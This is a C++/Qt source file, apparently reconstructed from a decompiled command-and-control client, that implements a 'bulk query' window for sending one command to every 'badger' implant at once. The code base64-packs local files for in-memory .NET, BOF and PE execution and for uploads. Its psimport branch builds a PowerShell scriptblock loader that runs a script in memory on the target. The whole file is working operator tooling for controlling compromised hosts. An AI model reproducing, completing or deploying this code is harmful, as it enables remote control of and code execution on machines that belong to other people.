// BulkQuery - reconstructed from commander binary symbols and decompilation.
#include "BulkQuery.h"
#include "ui/ui_BulkQuery.h"
#include "apistub/all.h"
#include "MessageInfoWindow.h"
#include <QCompleter>
#include <QFile>
#include <QFileInfo>
#include <QJsonDocument>
#include <QJsonObject>
#include <QJsonValue>
#include <QKeyEvent>
#include <QLineEdit>
#include <QMap>
#include <QProcess>
#include <QRegularExpression>
#include <QUuid>

namespace {
QMap<QString, BadgerHelpManager> *bulkHelpMap(BulkQuery *self) {
    return static_cast<QMap<QString, BadgerHelpManager> *>(
        self->property("_help_map_ptr").value<void *>());
}

QStringList bulkCommandList(BulkQuery *self) {
    QStringList list = self->property("_command_list").toStringList();
    if (list.isEmpty())
        list = self->property("_commands").toStringList();
    if (!list.isEmpty())
        return list;
    if (QMap<QString, BadgerHelpManager> *map = bulkHelpMap(self)) {
        for (auto it = map->constBegin(); it != map->constEnd(); ++it) {
            if (it.key() != QString::fromUtf8("help"))
                list.append(it.key());
        }
    }
    return list;
}

QString bulkProp(BulkQuery *self, const char *name, const char *fallback = nullptr) {
    const QString value = self->property(name).toString();
    if (!value.isEmpty() || !fallback)
        return value;
    return self->property(fallback).toString();
}

void bulkShowMessage(BulkQuery *self, const QString &message, const QString &title) {
    auto *w = new MessageInfoWindow(message, title, self);
    w->show();
}

bool bulkHelpFunction(BulkQuery *self, QString *cmd) {
    if (!cmd)
        return false;
    const QString original = *cmd;
    if (original.isEmpty())
        return false;
    if (original == QString::fromUtf8("help")) {
        bulkShowMessage(self, QString::fromUtf8("The 'help' command is not supported in Riot Control"),
                        QString::fromUtf8("Error"));
        return false;
    }
    if (original == QString::fromUtf8("cls"))
        return false;

    const QStringList parts = QProcess::splitCommand(QStringView(original));
    if (parts.isEmpty())
        return false;
    const QString token = parts.value(0);
    const QStringList commandList = bulkCommandList(self);
    QMap<QString, BadgerHelpManager> *helpMap = bulkHelpMap(self);
    if (!commandList.contains(token, Qt::CaseSensitive)
        || (helpMap && !helpMap->contains(token))) {
        bulkShowMessage(self, QString::fromUtf8("Invalid Command"), QString::fromUtf8("Error"));
        return false;
    }
    if (token == QString::fromUtf8("help"))
        return false;

    const bool singleFileCommand =
        token == QString::fromUtf8("sharpreflect")
        || token == QString::fromUtf8("sharpinline")
        || token == QString::fromUtf8("loadr")
        || token == QString::fromUtf8("coffexec")
        || token == QString::fromUtf8("memexec");
    if (singleFileCommand) {
        const QString path = parts.value(1);
        if (!QFileInfo::exists(path)) {
            bulkShowMessage(self, QString::fromUtf8("File not found"), QString::fromUtf8("Error"));
            return false;
        }
        QFile file(path);
        if (!file.open(QIODevice::ReadOnly)) {
            bulkShowMessage(self, QString::fromUtf8("File not found"), QString::fromUtf8("Error"));
            return false;
        }
        const QString encoded = QString::fromUtf8(file.readAll().toBase64());
        QStringList out;
        out << parts.value(0) << path << encoded;
        for (int i = 2; i < parts.size(); ++i) {
            const QString arg = parts.at(i);
            if (arg.contains(QString::fromUtf8(" ")))
                out << (QString::fromUtf8("\"") + arg + QString::fromUtf8("\""));
            else
                out << arg;
        }
        *cmd = out.join(QString::fromUtf8(" "));
        return true;
    }

    if (token == QString::fromUtf8("set_coffargs")) {
        if (parts.size() <= 1)
            return true;
        QStringList out;
        out << parts.value(0);
        for (int i = 1; i < parts.size(); ++i) {
            const QString path = parts.at(i);
            if (!QFileInfo::exists(path)) {
                bulkShowMessage(self, QString::fromUtf8("File not found"), QString::fromUtf8("Error"));
                return false;
            }
            QFile file(path);
            if (!file.open(QIODevice::ReadOnly)) {
                bulkShowMessage(self, QString::fromUtf8("File not found"), QString::fromUtf8("Error"));
                return false;
            }
            const QString encoded = QString::fromUtf8(file.readAll().toBase64());
            out << path << encoded;
        }
        *cmd = out.join(QString::fromUtf8(" "));
        return true;
    }

    if (token == QString::fromUtf8("sharescan")) {
        const QString path = parts.value(1);
        if (!QFileInfo::exists(path)) {
            bulkShowMessage(self, QString::fromUtf8("File not found"), QString::fromUtf8("Error"));
            return false;
        }
        QFile file(path);
        if (!file.open(QIODevice::ReadOnly)) {
            bulkShowMessage(self, QString::fromUtf8("File not found"), QString::fromUtf8("Error"));
            return false;
        }
        const QString encoded = QString::fromUtf8(file.readAll().toBase64());
        QStringList out;
        out << parts.value(0) << path << encoded;
        *cmd = out.join(QString::fromUtf8(" "));
        return true;
    }

    if (token == QString::fromUtf8("upload")) {
        const QString path = parts.value(1);
        if (!QFileInfo::exists(path)) {
            bulkShowMessage(self, QString::fromUtf8("File '") + path + QString::fromUtf8("' not found"),
                            QString::fromUtf8("Error"));
            return false;
        }
        QFile file(path);
        if (!file.open(QIODevice::ReadOnly)) {
            bulkShowMessage(self, QString::fromUtf8("File not found"), QString::fromUtf8("Error"));
            return false;
        }
        const QString encoded = QString::fromUtf8(file.readAll().toBase64());
        if (file.size() > 52428800) {
            bulkShowMessage(self,
                QString::fromUtf8("[WARNING] >> Uploading large file. Your badger might not check in for sometime while it downloads a large file.\n"),
                QString::fromUtf8("Info"));
        }
        const QString baseName = path.split(QString::fromUtf8("/")).last();
        *cmd = QString::fromUtf8("upload ") + baseName + QString::fromUtf8(" ") + encoded;
        return true;
    }

    if (token == QString::fromUtf8("psimport")) {
        const QString path = parts.value(1);
        if (!QFileInfo::exists(path)) {
            bulkShowMessage(self, QString::fromUtf8("File '") + path + QString::fromUtf8("' not found"),
                            QString::fromUtf8("Error"));
            return false;
        }
        QFile file(path);
        if (!file.open(QIODevice::ReadOnly)) {
            bulkShowMessage(self, QString::fromUtf8("File not found\n"), QString::fromUtf8("Error"));
            return false;
        }
        const QByteArray content = file.readAll();
        QString rnd;
        self->generateRandomString(&rnd);
        const QString script = QString::fromUtf8("$") + rnd + QString::fromUtf8("=@'\n")
            + QString::fromUtf8(content) + QString::fromUtf8("\n'@;$i_scptblk = [scriptblock]::Create(\"$")
            + rnd + QString::fromUtf8("\");New-Module -ScriptBlock $i_scptblk;");
        const QString encoded = QString::fromUtf8(script.toUtf8().toBase64());
        *cmd = *cmd + QString::fromUtf8(" ") + encoded;
        return true;
    }

    // All other recognised commands are sent unchanged.
    return true;
}
} // namespace

BulkQuery::BulkQuery(QWidget *parent) : QWidget(parent), ui(new Ui::BulkQuery) {
    ui->setupUi(this);
    // recovered partial: original ctor took (QMap<QString,BadgerHelpManager>, QWebSocket*,
    // QString &listener).  The generated header only has QWidget*, so the map, listener
    // and websocket are carried by dynamic properties (_help_map_ptr, _listener, _ws).
    const QStringList commands = bulkCommandList(this);
    QCompleter *completer = new QCompleter(commands, this);
    completer->setCaseSensitivity(Qt::CaseSensitive);
    completer->setCompletionMode(QCompleter::InlineCompletion);
    ui->lineEdit_cmd->setCompleter(completer);
    ui->lineEdit_cmd->installEventFilter(this);
    ui->lineEdit_cmd->setFocusPolicy(Qt::WheelFocus);
    ui->lineEdit_cmd->setFocus(Qt::OtherFocusReason);
    connect(ui->lineEdit_cmd, &QLineEdit::returnPressed, this,
            &BulkQuery::on_lineEdit_cmd_returnPressed);
}

BulkQuery::~BulkQuery() { delete ui; }
bool BulkQuery::eventFilter(QObject *watched, QEvent *event) {
    if (watched == ui->lineEdit_cmd && event && event->type() == QEvent::KeyPress) {
        QKeyEvent *keyEvent = static_cast<QKeyEvent *>(event);
        if (keyEvent->key() == Qt::Key_Tab) {
            ui->lineEdit_cmd->setCursorPosition(ui->lineEdit_cmd->text().size());
            return true;
        }
    }
    return false;
}

void BulkQuery::help_fuction(QString *cmd) {
    // recovered partial: original returned bool; generated header declares void,
    // so the outcome is exposed through the _help_ok dynamic property.
    setProperty("_help_ok", bulkHelpFunction(this, cmd));
}

void BulkQuery::generateRandomString(QString *out) {
    if (!out)
        return;
    *out = QUuid::createUuid().toString();
    out->replace(QRegularExpression(QString::fromUtf8("\\{|\\}|-")), QString());
    *out = out->left(16);
}

void BulkQuery::on_lineEdit_cmd_returnPressed() {
    const QString text = ui->lineEdit_cmd->text();
    if (text.isEmpty())
        return;
    const QString trimmed = text.trimmed();
    ui->lineEdit_cmd->clear();
    if (trimmed == QString::fromUtf8("clear")) {
        bulkShowMessage(this, QString::fromUtf8("This Command is not supported in Riot mode"),
                        QString::fromUtf8("Error"));
        return;
    }
    const QStringList firstParts = trimmed.split(QString::fromUtf8(" "), Qt::KeepEmptyParts, Qt::CaseSensitive);
    if (firstParts.value(0) == QString::fromUtf8("note")) {
        bulkShowMessage(this, QString::fromUtf8("This Command is not supported in Riot mode"),
                        QString::fromUtf8("Error"));
        return;
    }
    const QStringList parts = trimmed.split(QString::fromUtf8(" "), Qt::KeepEmptyParts, Qt::CaseSensitive);
    const QString token = parts.value(0);
    if (!bulkCommandList(this).contains(token, Qt::CaseSensitive)) {
        bulkShowMessage(this, QString::fromUtf8("Invalid Command"), QString::fromUtf8("Error"));
        return;
    }
    if (token == QString::fromUtf8("timeloop")) {
        bulkShowMessage(this, QString::fromUtf8("This Command is not supported in Riot mode"),
                        QString::fromUtf8("Error"));
        return;
    }

    int minArgs = 0;
    if (QMap<QString, BadgerHelpManager> *helpMap = bulkHelpMap(this))
        minArgs = helpMap->value(token).minArgs;
    const QStringList argParts = trimmed.split(QString::fromUtf8(" "), Qt::KeepEmptyParts, Qt::CaseSensitive);
    if (minArgs > argParts.size()) {
        bulkShowMessage(this, QString::fromUtf8("Command requires more arguments"),
                        QString::fromUtf8("Error"));
        return;
    }

    QString cmd = trimmed;
    help_fuction(&cmd);
    if (!property("_help_ok").toBool())
        return;

    QJsonObject blkconfig;
    blkconfig.insert(QString::fromUtf8("listener"), bulkProp(this, "_listener", "_listener_name"));
    blkconfig.insert(QString::fromUtf8("cmd"), cmd);
    QJsonObject obj;
    obj.insert(QString::fromUtf8("task"), 18);
    obj.insert(QString::fromUtf8("blkconfig"), blkconfig);
    const QString msg = QString::fromUtf8(QJsonDocument(obj).toJson(QJsonDocument::Compact));
    if (QWebSocket *ws = qobject_cast<QWebSocket *>(property("_ws").value<QObject *>()))
        ws->sendTextMessage(msg);
}
